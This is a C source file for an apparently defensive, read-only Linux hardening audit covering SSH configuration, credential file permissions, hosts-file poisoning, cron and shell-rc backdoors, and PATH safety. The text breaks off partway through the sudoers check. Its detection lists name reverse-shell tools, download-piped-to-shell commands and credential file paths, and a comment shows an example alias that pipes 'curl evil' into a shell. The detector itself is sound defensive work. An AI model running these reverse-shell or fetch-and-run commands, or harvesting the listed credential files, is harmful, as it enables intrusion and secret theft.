/*
 * hlse_audit.c — System Hardening Quick-Audit
 *
 * Scans common attack surfaces for misconfigurations:
 *
 *   A1. SSH config audit      — PermitRootLogin, PasswordAuth, authorized_keys
 *   A2. Permission audit      — world-readable secrets, SUID anomalies
 *   A3. DNS/hosts poisoning   — /etc/hosts entries for banking/exchange domains
 *   A4. Cron persistence      — suspicious cron entries (wget, curl|sh, base64)
 *   A5. Firewall status       — iptables/nftables rule count
 *   A6. Shell startup-file backdoors — ~/.bashrc, ~/.profile, etc.
 *   A7. Sudoers NOPASSWD      — privilege escalation via passwordless sudo
 *   A8. Systemd user-unit persistence — $HOME/.config/systemd/user/ units
 *
 * All checks are read-only and non-destructive.
 * No network access. No root required (though some checks are richer
 * with root access).
 *
 * Build: gcc -O2 -c hlse_audit.c -I.
 */

#define _POSIX_C_SOURCE 200809L

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <ctype.h>
#include <sys/stat.h>
#include <dirent.h>
#include <fcntl.h>
#include <unistd.h>
#include <pwd.h>
#include <errno.h>
#include <arpa/inet.h>

#include "hlse_audit.h"
#include "hlse_util.h"

/* ─── helpers ─────────────────────────────────────────────────────────── */

static void
av_add(AuditVerdict *v, int delta, AuditSeverity sev,
       const char *fmt, ...) {
    va_list ap;
    if (v->n_findings >= HLSE_AUDIT_MAX_FINDINGS) return;
    v->findings[v->n_findings].severity = sev;
    v->score += delta;
    if (v->score > 100) v->score = 100;
    va_start(ap, fmt);
    vsnprintf(v->findings[v->n_findings].description,
              sizeof(v->findings[0].description), fmt, ap);
    hlse_sanitize_terminal(v->findings[v->n_findings].description);
    va_end(ap);
    v->n_findings++;
}

/* Record whether a check reached its evidence.
 *
 * "I read the file and found nothing wrong" and "I could not open the file"
 * are different claims, and only the first one clears anything. Collapsing
 * them is what let `audit` report 100/100 "hardened" on a host with
 * passwordless root sudo when run as a normal user: /etc/sudoers is 0440
 * root:root, so the check read nothing and then asserted a PASS anyway.
 *
 * Each hlse_audit_*() calls this exactly once, on every return path, with
 * `denied` nonzero when any of its sources existed but could not be opened.
 *
 * Denial, not reach, is the right predicate: /etc/sudoers.d is world-listable
 * while /etc/sudoers is 0440, so "opened at least one source" would still have
 * cleared A7 for an unprivileged caller that never saw the file that matters.
 * A source that is legitimately ABSENT (no SSH server, no user unit dir) is
 * not a denial — absence is itself a finding; unreadability is not.       */
static void
av_coverage(AuditVerdict *v, int denied) {
    if (denied) v->checks_skipped = 1;
    else        v->checks_run = 1;
}

/* Validate a resolver token as a complete IPv6 address, permitting the
 * nonempty scope suffix resolv.conf uses for link-local DNS. inet_pton is a
 * text conversion only — no resolver or socket operation is performed. */
static int
audit_ipv6_token_valid(const char *token) {
    struct in6_addr addr;
    char text[128];
    const char *zone = strchr(token, '%');
    const char *parse = token;

    if (zone) {
        size_t len = (size_t)(zone - token);
        if (len == 0 || len >= sizeof(text) || zone[1] == '\0' ||
            strchr(zone + 1, '%') != NULL)
            return 0;
        memcpy(text, token, len);
        text[len] = '\0';
        parse = text;
    }
    return inet_pton(AF_INET6, parse, &addr) == 1;
}

/* Advance past leading blanks in a config line; return NULL when the line
 * carries no content (comment, blank, or bare newline).
 *
 * Eight loops open-coded this. They had drifted apart: five treated a line
 * that is only whitespace ('\0' after the skip) as empty, three did not, so
 * the same file could be read two ways depending on which check happened to
 * be nearby. One definition means one behaviour. */
static char *
config_line_content(char *line) {
    char *p = line;
    while (*p == ' ' || *p == '\t') p++;
    if (*p == '#' || *p == '\n' || *p == '\r' || *p == '\0') return NULL;
    return p;
}

static int
file_contains(const char *path, const char *needle) {
    FILE *fp = hlse_open_system_file(path);
    char line[2048];
    if (!fp) return -1; /* cannot read */
    while (fgets(line, sizeof(line), fp)) {
        if (strstr(line, needle)) { fclose(fp); return 1; }
    }
    fclose(fp);
    return 0;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A1: SSH Configuration Audit
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_ssh(void) {
    AuditVerdict v;
    const char *sshd_conf = "/etc/ssh/sshd_config";
    int denied = 0;

    memset(&v, 0, sizeof(v));

    /* Check sshd_config */
    {
        FILE *fp;
        errno = 0;
        fp = hlse_open_system_file(sshd_conf);
        if (!fp) {
            /* Absent means there is no SSH server to misconfigure — a real
             * determination. Present-but-unreadable means we learned nothing. */
            if (errno == ENOENT) {
                av_add(&v, 0, AUDIT_INFO, "A1: Cannot read %s (no SSH server?)",
                       sshd_conf);
            } else {
                denied = 1;
                av_add(&v, 0, AUDIT_INFO,
                       "A1: Cannot read %s (%s) — SSH hardening was NOT "
                       "checked", sshd_conf, strerror(errno));
            }
        } else {
            char line[1024];
            int root_login_found = 0;
            int password_auth_found = 0;

            while (fgets(line, sizeof(line), fp)) {
                /* Skip comments */
                char *p = config_line_content(line);
                if (!p) continue;

                if (strstr(p, "PermitRootLogin")) {
                    root_login_found = 1;
                    if (strstr(p, "yes")) {
                        av_add(&v, 30, AUDIT_HIGH,
                            "A1: PermitRootLogin yes — root SSH access enabled");
                    } else if (strstr(p, "no") || strstr(p, "prohibit-password")) {
                        av_add(&v, 0, AUDIT_PASS,
                            "A1: PermitRootLogin properly restricted");
                    }
                }
                if (strstr(p, "PasswordAuthentication")) {
                    password_auth_found = 1;
                    if (strstr(p, "yes")) {
                        av_add(&v, 20, AUDIT_MEDIUM,
                            "A1: PasswordAuthentication yes — brute-force risk");
                    }
                }
                if (strncmp(p, "Protocol", 8) == 0 && strstr(p, "1")) {
                    av_add(&v, 40, AUDIT_HIGH,
                        "A1: Protocol 1 enabled — SSHv1 is cryptographically broken");
                }
                if (strncmp(p, "MaxAuthTries", 12) == 0) {
                    int tries = 0;
                    const char *tp = p + 12;
                    while (*tp == ' ' || *tp == '\t') tp++;
                    tries = atoi(tp);
                    if (tries > 3) {
                        av_add(&v, 10, AUDIT_LOW,
                            "A1: MaxAuthTries %d > 3 — consider reducing to "
                            "limit brute-force attempts", tries);
                    }
                }
                if (strncmp(p, "PermitEmptyPasswords", 20) == 0
                    && strstr(p, "yes")) {
                    av_add(&v, 50, AUDIT_HIGH,
                        "A1: PermitEmptyPasswords yes — accounts with no "
                        "password are accessible over SSH");
                }
                if (strncmp(p, "X11Forwarding", 13) == 0 && strstr(p, "yes")) {
                    av_add(&v, 15, AUDIT_MEDIUM,
                        "A1: X11Forwarding yes — enables display forwarding "
                        "which can be abused for screen capture / keylogging");
                }
                if (strncmp(p, "AllowTcpForwarding", 18) == 0 && strstr(p, "yes")) {
                    av_add(&v, 15, AUDIT_MEDIUM,
                        "A1: AllowTcpForwarding yes — enables TCP tunneling, "
                        "allowing port-forwarding pivots through this host");
                }
                if (strncmp(p, "LoginGraceTime", 14) == 0) {
                    int grace = 0;
                    const char *gp = p + 14;
                    while (*gp == ' ' || *gp == '\t') gp++;
                    grace = atoi(gp);
                    if (grace > 60 || grace == 0) {
                        av_add(&v, 5, AUDIT_LOW,
                            "A1: LoginGraceTime %d — consider setting to 30s "
                            "to limit connection slot exhaustion", grace);
                    }
                }
            }
            fclose(fp);

            if (!root_login_found) {
                av_add(&v, 15, AUDIT_MEDIUM,
                    "A1: PermitRootLogin not explicitly set (default may be 'yes')");
            }
            if (!password_auth_found) {
                av_add(&v, 10, AUDIT_LOW,
                    "A1: PasswordAuthentication not explicitly set");
            }
        }
    }

    av_coverage(&v, denied);

    /* Check ~/.ssh/authorized_keys permissions */
    {
        const char *home = getenv("HOME");
        if (home) {
            char ak_path[512];
            struct stat st;
            snprintf(ak_path, sizeof(ak_path), "%s/.ssh/authorized_keys", home);
            if (stat(ak_path, &st) == 0) {
                if (st.st_mode & 0077) {
                    av_add(&v, 25, AUDIT_HIGH,
                        "A1: authorized_keys is group/world-accessible "
                        "(mode %04o)", st.st_mode & 0777);
                }
            }
        }
    }

    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A2: Permission Audit
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_permissions(void) {
    AuditVerdict v;
    memset(&v, 0, sizeof(v));
    /* stat() on a fixed /etc path needs only directory search permission, so
     * this check always reaches its evidence for any caller that can run. */
    av_coverage(&v, 0);

    /* Check common secret files for world-readable permissions */
    {
        const char *sensitive_files[] = {
            "/etc/shadow", "/etc/gshadow",
            NULL
        };
        int i;
        for (i = 0; sensitive_files[i]; i++) {
            struct stat st;
            if (stat(sensitive_files[i], &st) == 0) {
                if (st.st_mode & 0004) {
                    av_add(&v, 40, AUDIT_CRITICAL,
                        "A2: %s is world-readable (mode %04o)",
                        sensitive_files[i], st.st_mode & 0777);
                }
            }
        }
    }

    /* Check home directory credential and key files */
    {
        const char *home = getenv("HOME");
        if (home) {
            /* { relative path, max permissive bits, score, description } */
            static const struct {
                const char *rel;
                unsigned    bad_bits;  /* mode bits that trigger alert */
                int         score;
                const char *label;
            } HOME_SECRETS[] = {
                { ".env",              0077, 25, "A2: ~/.env is group/world-accessible" },
                { ".aws/credentials",  0077, 35, "A2: ~/.aws/credentials is group/world-accessible" },
                { ".ssh/id_rsa",       0077, 40, "A2: SSH private key ~/.ssh/id_rsa is group/world-accessible" },
                { ".ssh/id_ed25519",   0077, 40, "A2: SSH private key ~/.ssh/id_ed25519 is group/world-accessible" },
                { ".ssh/id_ecdsa",     0077, 40, "A2: SSH private key ~/.ssh/id_ecdsa is group/world-accessible" },
                { ".netrc",            0077, 35, "A2: ~/.netrc (FTP/curl credentials) is group/world-accessible" },
                { ".pgpass",           0077, 30, "A2: ~/.pgpass (PostgreSQL passwords) is group/world-accessible" },
                { ".gnupg/secring.gpg",0077, 35, "A2: GPG secret keyring is group/world-accessible" },
                /* Container / cloud / package credential files */
                { ".docker/config.json", 0077, 35, "A2: ~/.docker/config.json (Docker auth) is group/world-accessible" },
                { ".kube/config",        0077, 40, "A2: ~/.kube/config (Kubernetes credentials) is group/world-accessible" },
                { ".npmrc",              0077, 30, "A2: ~/.npmrc (npm auth token) is group/world-accessible" },
                { ".pypirc",             0077, 25, "A2: ~/.pypirc (PyPI credentials) is group/world-accessible" },
                { ".git-credentials",    0077, 35, "A2: ~/.git-credentials (Git HTTP credentials) is group/world-accessible" },
                /* Cloud SDK credential files */
                { ".config/gcloud/application_default_credentials.json",
                                         0077, 40, "A2: GCP application_default_credentials is group/world-accessible" },
                { ".config/gh/hosts.yml",0077, 35, "A2: GitHub CLI credentials (~/.config/gh/hosts.yml) is group/world-accessible" },
                { ".terraform.d/credentials.tfrc.json",
                                         0077, 35, "A2: Terraform Cloud token is group/world-accessible" },
                { ".azure/credentials",  0077, 35, "A2: Azure CLI credentials (~/.azure/credentials) is group/world-accessible" },
                { ".heroku/credentials.json",
                                         0077, 30, "A2: Heroku credentials are group/world-accessible" },
                { NULL, 0, 0, NULL }
            };
            int i;
            for (i = 0; HOME_SECRETS[i].rel; i++) {
                char path[512];
                struct stat st;
                snprintf(path, sizeof(path), "%s/%s", home, HOME_SECRETS[i].rel);
                if (stat(path, &st) == 0 &&
                    (st.st_mode & HOME_SECRETS[i].bad_bits)) {
                    av_add(&v, HOME_SECRETS[i].score, AUDIT_HIGH,
                        "%s (mode %04o)",
                        HOME_SECRETS[i].label, st.st_mode & 0777);
                }
            }
        }
    }

    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A3: DNS / Hosts File Poisoning Detection
 * ═══════════════════════════════════════════════════════════════════════ */

static const char *SENSITIVE_DOMAINS[] = {
    /* US Banks */
    "chase.com", "bankofamerica.com", "wellsfargo.com", "citibank.com",
    "hsbc.com", "barclays.co.uk",
    /* EU Banks */
    "ing.com", "bnpparibas.com", "deutschebank.com", "unicredit.eu",
    "santander.com", "bbva.com",
    /* JP banks */
    "mizuhobank.co.jp", "smbc.co.jp", "bk.mufg.jp",
    "rakuten-bank.co.jp", "japannetbank.co.jp",
    /* Crypto exchanges */
    "coinbase.com", "binance.com", "kraken.com", "bitflyer.jp",
    "bybit.com", "okx.com", "huobi.com", "kucoin.com",
    "gate.io", "bitfinex.com", "gemini.com", "upbit.com",
    /* US Banks (additional) */
    "usbank.com", "capitalone.com", "truist.com",
    /* Payment */
    "paypal.com", "stripe.com", "wise.com", "cashapp.com", "cash.app",
    "venmo.com", "zellepay.com",
    /* Brokerages */
    "robinhood.com", "etrade.com", "fidelity.com", "schwab.com",
    "tdameritrade.com", "vanguard.com",
    /* Auth providers */
    "accounts.google.com", "login.microsoftonline.com",
    "appleid.apple.com", "icloud.com",
    /* Cloud management consoles — high-value redirect targets */
    "console.aws.amazon.com", "console.cloud.google.com", "portal.azure.com",
    /* SSO/identity */
    "github.com", "okta.com", "auth0.com",
    /* Major social / communication auth targets */
    "twitter.com", "x.com", "facebook.com", "instagram.com",
    "discord.com", "telegram.org",
    /* Subscription services — account credential theft */
    "netflix.com", "spotify.com",
    /* Hardware wallets / non-custodial */
    "metamask.io", "ledger.com", "trezor.io",
    NULL
};

AuditVerdict
hlse_audit_dns(void) {
    AuditVerdict v;
    FILE *fp;
    char line[1024];

    memset(&v, 0, sizeof(v));

    fp = hlse_open_system_file("/etc/hosts");
    if (!fp) {
        av_coverage(&v, 1);
        av_add(&v, 0, AUDIT_INFO,
               "A3: Cannot read /etc/hosts — hosts-file redirects were "
               "NOT checked");
        return v;
    }
    av_coverage(&v, 0);

    while (fgets(line, sizeof(line), fp)) {
        /* Skip comments and blank lines */
        char *p = config_line_content(line);
        if (!p) continue;

        /* Skip localhost entries */
        if (strstr(p, "127.0.0.1") && strstr(p, "localhost")) continue;
        if (strstr(p, "::1") && strstr(p, "localhost")) continue;

        /* Check if any sensitive domain appears in this hosts entry */
        {
            int i;
            char lower[1024];
            size_t k;
            for (k = 0; k < sizeof(lower) - 1 && p[k]; k++)
                lower[k] = (char)tolower((unsigned char)p[k]);
            lower[k] = '\0';

            for (i = 0; SENSITIVE_DOMAINS[i]; i++) {
                if (strstr(lower, SENSITIVE_DOMAINS[i])) {
                    /* This domain is being redirected via /etc/hosts */
                    av_add(&v, 60, AUDIT_CRITICAL,
                        "A3: HOSTS POISONING — %s redirected in /etc/hosts",
                        SENSITIVE_DOMAINS[i]);
                }
            }
        }
    }
    fclose(fp);

    /* Check resolv.conf for suspicious DNS */
    fp = hlse_open_system_file("/etc/resolv.conf");
    if (fp) {
        int nameserver_count = 0;
        while (fgets(line, sizeof(line), fp)) {
            if (strncmp(line, "nameserver", 10) == 0) {
                nameserver_count++;
                /* Check for suspicious nameservers (non-well-known). The
                 * exemption is keyed to a complete valid address token: a
                 * malformed string such as "8.8.8.8evil" must not inherit
                 * trust because a well-known address is a substring of it. */
                char *ns = line + 10;
                char token[64];
                while (*ns == ' ') ns++;
                if (sscanf(ns, "%63s", token) == 1) {
                    struct in_addr a4;
                    int valid4 = inet_pton(AF_INET, token, &a4) == 1;
                    int valid6 = audit_ipv6_token_valid(token);
                    int known = (valid4 || valid6) &&
                        (strcmp(token, "8.8.8.8") == 0 ||
                         strcmp(token, "8.8.4.4") == 0 ||
                         strcmp(token, "1.1.1.1") == 0 ||
                         strcmp(token, "1.0.0.1") == 0 ||
                         strcmp(token, "9.9.9.9") == 0 ||
                         (valid4 && strncmp(token, "208.67.", 7) == 0) ||
                         (valid4 && strncmp(token, "127.0.0.", 8) == 0) ||
                         (valid6 && (strcmp(token, "::1") == 0 ||
                                     strncmp(token, "::1%", 4) == 0)));
                    if (!known) {
                        av_add(&v, 15, AUDIT_MEDIUM,
                            "A3: Custom nameserver: %.30s (verify this is intentional)",
                            token);
                    }
                }
            }
        }
        fclose(fp);
    }

    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A4: Cron Persistence Detection
 * ═══════════════════════════════════════════════════════════════════════ */

static const char *SUSPICIOUS_CRON_PATTERNS[] = {
    "curl ", "wget ", "curl|", "wget|",
    "| sh", "| bash", "|sh", "|bash",
    "base64 -d", "base64 --decode",
    "/dev/tcp/", "nc -e", "ncat -e",
    "python -c", "python3 -c", "perl -e",
    "eval(", "exec(",
    ".onion",
    "chmod 777", "chmod +s",
    /* Additional reverse-shell and persistence patterns */
    "bash -i", "socat ", "mkfifo ",
    "ruby -e", "php -r", "node -e",
    "openssl s_client", "telnet ",
    "xterm -display",
    "msfvenom", "meterpreter",
    NULL
};

AuditVerdict
hlse_audit_cron(void) {
    AuditVerdict v;
    const char *denied_src = NULL;
    memset(&v, 0, sizeof(v));

    /* Check user's crontab */
    {
        const char *cron_paths[] = {
            "/var/spool/cron/crontabs/",  /* Debian/Ubuntu */
            "/var/spool/cron/",           /* RHEL/CentOS */
            NULL
        };
        int pi;
        for (pi = 0; cron_paths[pi]; pi++) {
            DIR *d;
            errno = 0;
            d = opendir(cron_paths[pi]);
            /* A spool dir that does not exist is a real answer (this distro
             * keeps crontabs elsewhere); one that exists but is 0730
             * root:crontab means an unprivileged run learned nothing.      */
            if (!d) {
                if (errno != ENOENT) denied_src = cron_paths[pi];
                continue;
            }
            {
                struct dirent *ent;
                while ((ent = readdir(d)) != NULL) {
                    char path[512];
                    FILE *fp;
                    char line[2048];

                    if (ent->d_name[0] == '.') continue;
                    snprintf(path, sizeof(path), "%s%s",
                             cron_paths[pi], ent->d_name);
                    /* Open with O_NOFOLLOW|O_NONBLOCK and require a regular
                     * file: a FIFO planted in the cron dir would otherwise
                     * block fopen()/fgets() indefinitely, and a symlink
                     * could redirect the read elsewhere.                 */
                    {
                        int cfd = open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK);
                        struct stat cst;
                        if (cfd < 0) continue;
                        if (fstat(cfd, &cst) != 0 || !S_ISREG(cst.st_mode)) {
                            close(cfd);
                            continue;
                        }
                        fp = fdopen(cfd, "r");
                        if (!fp) { close(cfd); continue; }
                    }

                    while (fgets(line, sizeof(line), fp)) {
                        int i;
                        char *p = config_line_content(line);
                        if (!p) continue;

                        for (i = 0; SUSPICIOUS_CRON_PATTERNS[i]; i++) {
                            if (strstr(p, SUSPICIOUS_CRON_PATTERNS[i])) {
                                av_add(&v, 40, AUDIT_HIGH,
                                    "A4: Suspicious cron entry in %s: "
                                    "%.60s", ent->d_name, p);
                                break;
                            }
                        }
                    }
                    fclose(fp);
                }
            }
            closedir(d);
        }
    }

    /* Also check /etc/cron.d/ and related system cron locations */
    {
        /* Directories containing cron-triggered scripts */
        const char *cron_dirs[] = {
            "/etc/cron.d",
            "/etc/cron.hourly",
            "/etc/cron.daily",
            "/etc/cron.weekly",
            "/etc/cron.monthly",
            NULL
        };
        int ci;
        for (ci = 0; cron_dirs[ci]; ci++) {
            DIR *d;
            errno = 0;
            d = opendir(cron_dirs[ci]);
            if (!d) {
                if (errno != ENOENT) denied_src = cron_dirs[ci];
                continue;
            }
            {
                struct dirent *ent;
                while ((ent = readdir(d)) != NULL) {
                    char path[512];
                    int i;
                    if (ent->d_name[0] == '.') continue;
                    snprintf(path, sizeof(path), "%s/%s",
                             cron_dirs[ci], ent->d_name);
                    for (i = 0; SUSPICIOUS_CRON_PATTERNS[i]; i++) {
                        int r = file_contains(path, SUSPICIOUS_CRON_PATTERNS[i]);
                        if (r == 1) {
                            av_add(&v, 35, AUDIT_HIGH,
                                "A4: Suspicious pattern in %s/%s: '%s'",
                                cron_dirs[ci], ent->d_name,
                                SUSPICIOUS_CRON_PATTERNS[i]);
                            break;
                        }
                    }
                }
            }
            closedir(d);
        }
    }

    /* Check /etc/crontab (system-wide crontab, includes username field) */
    {
        FILE *fp;
        errno = 0;
        fp = hlse_open_system_file("/etc/crontab");
        if (!fp && errno != ENOENT) denied_src = "/etc/crontab";
        if (fp) {
            char line[2048];
            while (fgets(line, sizeof(line), fp)) {
                int i;
                char *p = config_line_content(line);
                if (!p) continue;
                for (i = 0; SUSPICIOUS_CRON_PATTERNS[i]; i++) {
                    if (strstr(p, SUSPICIOUS_CRON_PATTERNS[i])) {
                        av_add(&v, 40, AUDIT_HIGH,
                            "A4: Suspicious pattern in /etc/crontab: '%s'",
                            SUSPICIOUS_CRON_PATTERNS[i]);
                        break;
                    }
                }
            }
            fclose(fp);
        }
    }

    av_coverage(&v, denied_src != NULL);
    if (denied_src)
        av_add(&v, 0, AUDIT_INFO,
               "A4: Cannot read %s (cron spool dirs are typically 0730 "
               "root:crontab) — cron persistence was NOT fully checked; "
               "re-run as root", denied_src);
    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A5: Insecure $PATH
 *
 * A writable or current-directory entry in PATH lets an attacker plant a
 * binary that runs under the user's identity for any unqualified command.
 * We flag two well-known footguns: '.' / an empty element (the current
 * directory), and a world-writable directory without the sticky bit.
 * User-owned dirs (e.g. ~/.local/bin) are intentionally NOT flagged.
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_path(void) {
    AuditVerdict v;
    const char *path = getenv("PATH");
    const char *s;
    int flagged_cwd = 0;

    memset(&v, 0, sizeof(v));
    /* $PATH comes from the environment: always available, never privileged. */
    av_coverage(&v, 0);
    if (!path || !*path) {
        av_add(&v, 0, AUDIT_INFO, "A5: PATH is empty or unset");
        return v;
    }

    for (s = path; ; ) {
        const char *colon = strchr(s, ':');
        size_t len = colon ? (size_t)(colon - s) : strlen(s);

        if (len == 0 || (len == 1 && s[0] == '.')) {
            if (!flagged_cwd) {
                av_add(&v, 30, AUDIT_HIGH,
                    "A5: current directory ('.' or empty element) in PATH — "
                    "a planted binary in any cwd can hijack commands");
                flagged_cwd = 1;
            }
        } else if (len < 1024) {
            char dir[1024];
            struct stat st;
            memcpy(dir, s, len);
            dir[len] = '\0';
            if (stat(dir, &st) == 0 && S_ISDIR(st.st_mode) &&
                (st.st_mode & S_IWOTH) && !(st.st_mode & S_ISVTX)) {
                av_add(&v, 35, AUDIT_HIGH,
                    "A5: world-writable directory in PATH: %.180s (mode %04o)",
                    dir, (unsigned)(st.st_mode & 07777));
            }
        }

        if (!colon) break;
        s = colon + 1;
    }

    if (v.n_findings == 0)
        av_add(&v, 0, AUDIT_PASS, "A5: PATH has no writable or '.' entries");
    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A6: Shell startup-file backdoors
 *
 * Appending to ~/.bashrc / ~/.zshrc / ~/.profile is a classic, low-effort
 * persistence and reverse-shell mechanism. We scan the common login/rc files
 * for a small set of HIGH-confidence execution patterns; benign rc lines do
 * not contain reverse-shell device paths or download-piped-to-shell.
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_shellrc(void) {
    AuditVerdict v;
    const char *home = getenv("HOME");
    const char *files[] = {
        ".bashrc", ".bash_profile", ".bash_login", ".bash_logout",
        ".profile", ".zshrc", ".zprofile", ".zlogin", ".zlogout",
        ".config/fish/config.fish", NULL
    };
    int fi;

    memset(&v, 0, sizeof(v));
    if (!home) {
        av_coverage(&v, 1);
        av_add(&v, 0, AUDIT_INFO, "A6: HOME unset — cannot check shell rc files");
        return v;
    }
    av_coverage(&v, 0);

    for (fi = 0; files[fi]; fi++) {
        char path[512];
        FILE *fp;
        char line[2048];
        int lineno = 0;

        snprintf(path, sizeof(path), "%s/%s", home, files[fi]);
        fp = hlse_open_system_file(path);   /* follows symlinked dotfiles */
        if (!fp) continue;

        while (fgets(line, sizeof(line), fp)) {
            char *p;
            lineno++;
            p = config_line_content(line);
            if (!p) continue;

            if (strstr(p, "/dev/tcp/") || strstr(p, "/dev/udp/")) {
                av_add(&v, 45, AUDIT_CRITICAL,
                    "A6: reverse-shell device path (/dev/tcp) in ~/%s:%d",
                    files[fi], lineno);
            }
            if (strstr(p, "nc -e") || strstr(p, "ncat -e") ||
                strstr(p, "nc.traditional -e")) {
                av_add(&v, 40, AUDIT_CRITICAL,
                    "A6: netcat -e reverse shell in ~/%s:%d", files[fi], lineno);
            }
            if ((strstr(p, "curl ") || strstr(p, "wget ")) &&
                (strstr(p, "| sh")   || strstr(p, "|sh") ||
                 strstr(p, "| bash") || strstr(p, "|bash"))) {
                av_add(&v, 35, AUDIT_HIGH,
                    "A6: download-piped-to-shell in ~/%s:%d "
                    "(persistence/backdoor)", files[fi], lineno);
            }
            if (strstr(p, "LD_PRELOAD=")) {
                av_add(&v, 20, AUDIT_MEDIUM,
                    "A6: LD_PRELOAD set in ~/%s:%d — verify the library is "
                    "trusted", files[fi], lineno);
            }
            if (strstr(p, "socat ") &&
                (strstr(p, "exec:") || strstr(p, "/bin/sh") ||
                 strstr(p, "/bin/bash"))) {
                av_add(&v, 45, AUDIT_CRITICAL,
                    "A6: socat reverse shell in ~/%s:%d", files[fi], lineno);
            }
            if (strstr(p, "bash -i") || strstr(p, "bash -c")) {
                av_add(&v, 30, AUDIT_HIGH,
                    "A6: interactive shell invocation in ~/%s:%d",
                    files[fi], lineno);
            }
            if (strstr(p, "mkfifo ") &&
                (strstr(p, "nc ") || strstr(p, "ncat ") ||
                 strstr(p, "bash") || strstr(p, "sh"))) {
                av_add(&v, 45, AUDIT_CRITICAL,
                    "A6: named-pipe reverse shell (mkfifo+nc) in ~/%s:%d",
                    files[fi], lineno);
            }
            /* PROMPT_COMMAND injection — every command prompt executes payload */
            if (strstr(p, "PROMPT_COMMAND") &&
                (strstr(p, "curl ") || strstr(p, "wget ") ||
                 strstr(p, "/dev/tcp") || strstr(p, "nc ") ||
                 strstr(p, "eval ") || strstr(p, "base64"))) {
                av_add(&v, 40, AUDIT_CRITICAL,
                    "A6: PROMPT_COMMAND injection in ~/%s:%d — "
                    "payload runs on every shell prompt", files[fi], lineno);
            }
            /* function() override of system commands — rootkit-style hiding */
            if (strncmp(p, "function ", 9) == 0 || strncmp(p, "function\t", 9) == 0) {
                /* common commands hijacked to hide malware from ps/ls/top */
                static const char *hid[] = {
                    "ls(", "ps(", "top(", "netstat(", "ss(", "lsof(",
                    "find(", "grep(", "who(", "id(", "ifconfig(", NULL
                };
                int hi;
                for (hi = 0; hid[hi]; hi++) {
                    if (strstr(p, hid[hi])) {
                        av_add(&v, 35, AUDIT_HIGH,
                            "A6: system command '%.*s' overridden by shell "
                            "function in ~/%s:%d — possible rootkit persistence",
                            (int)(strchr(hid[hi], '(') - hid[hi]),
                            hid[hi], files[fi], lineno);
                        break;
                    }
                }
            }
            /* alias hijacking of system commands — rootkit-style hiding.
             * e.g. alias ls='ls | grep -v malware' to hide files, or
             * alias sudo='curl evil|sh; sudo' to steal credentials. */
            if (strncmp(p, "alias ", 6) == 0 || strncmp(p, "alias\t", 6) == 0) {
                static const char *halias[] = {
                    "ls=", "ps=", "top=", "netstat=", "ss=", "lsof=",
                    "find=", "grep=", "sudo=", "ssh=", "cat=", "cd=", NULL
                };
                int hi;
                for (hi = 0; halias[hi]; hi++) {
                    const char *a = strstr(p, halias[hi]);
                    /* the aliased target must invoke something dangerous */
                    if (a && (strstr(p, "curl") || strstr(p, "wget") ||
                              strstr(p, "/dev/tcp") || strstr(p, "nc ") ||
                              strstr(p, "eval") || strstr(p, "base64") ||
                              strstr(p, "grep -v") || strstr(p, "| grep") ||
                              strstr(p, "python") || strstr(p, "/tmp/"))) {
                        av_add(&v, 35, AUDIT_HIGH,
                            "A6: system command '%.*s' hijacked by alias in "
                            "~/%s:%d — possible rootkit/credential theft",
                            (int)(strchr(halias[hi], '=') - halias[hi]),
                            halias[hi], files[fi], lineno);
                        break;
                    }
                }
            }
        }
        fclose(fp);
    }

    /* /etc/profile.d/ — system-wide shell init scripts, all-user scope.
     * Malware dropped here runs for every interactive shell login.       */
    {
        DIR *d = opendir("/etc/profile.d");
        if (d) {
            struct dirent *ent;
            while ((ent = readdir(d)) != NULL) {
                char path[512];
                FILE *fp;
                char line[2048];
                int lineno = 0;

                if (ent->d_name[0] == '.') continue;
                snprintf(path, sizeof(path), "/etc/profile.d/%s", ent->d_name);
                fp = hlse_open_system_file(path);
                if (!fp) continue;

                while (fgets(line, sizeof(line), fp)) {
                    char *p;
                    lineno++;
                    p = config_line_content(line);
                    if (!p) continue;

                    if (strstr(p, "/dev/tcp/") || strstr(p, "/dev/udp/")) {
                        av_add(&v, 55, AUDIT_CRITICAL,
                            "A6: reverse-shell device path in system-wide "
                            "/etc/profile.d/%s:%d (affects ALL users)",
                            ent->d_name, lineno);
                    }
                    if ((strstr(p, "curl ") || strstr(p, "wget ")) &&
                        (strstr(p, "| sh")   || strstr(p, "|sh") ||
                         strstr(p, "| bash") || strstr(p, "|bash"))) {
                        av_add(&v, 50, AUDIT_CRITICAL,
                            "A6: download-piped-to-shell in system-wide "
                            "/etc/profile.d/%s:%d (affects ALL users)",
                            ent->d_name, lineno);
                    }
                    if (strstr(p, "nc -e") || strstr(p, "socat ")) {
                        av_add(&v, 50, AUDIT_CRITICAL,
                            "A6: reverse-shell tool in system-wide "
                            "/etc/profile.d/%s:%d (affects ALL users)",
                            ent->d_name, lineno);
                    }
                }
                fclose(fp);
            }
            closedir(d);
        }
    }

    if (v.n_findings == 0)
        av_add(&v, 0, AUDIT_PASS,
               "A6: No backdoor patterns in shell startup files");
    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A7: Sudoers NOPASSWD check
 *
 * A NOPASSWD entry in sudoers lets any process running as that user run
 * arbitrary commands as root without a password prompt — effectively
 * root-without-password on the affected user account. Flag both the main
 * sudoers file and any drop-in under /etc/sudoers.d/.
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_sudoers(void) {
    AuditVerdict v;
    const char *denied_src = NULL;
    memset(&v, 0, sizeof(v));

    /* Main sudoers file */
    {
        FILE *fp;
        errno = 0;
        fp = hlse_open_system_file("/etc/sudoers");
        /* Absent = sudo not installed, a real answer. Present-but-unreadable
         * (the 0440 root:root default) = we saw nothing.                   */
        if (!fp && errno != ENOENT) denied_src = "/etc/sudoers";
        if (fp) {
            char line[2048];
            int lineno = 0;
            while (fgets(line, sizeof(line), fp)) {
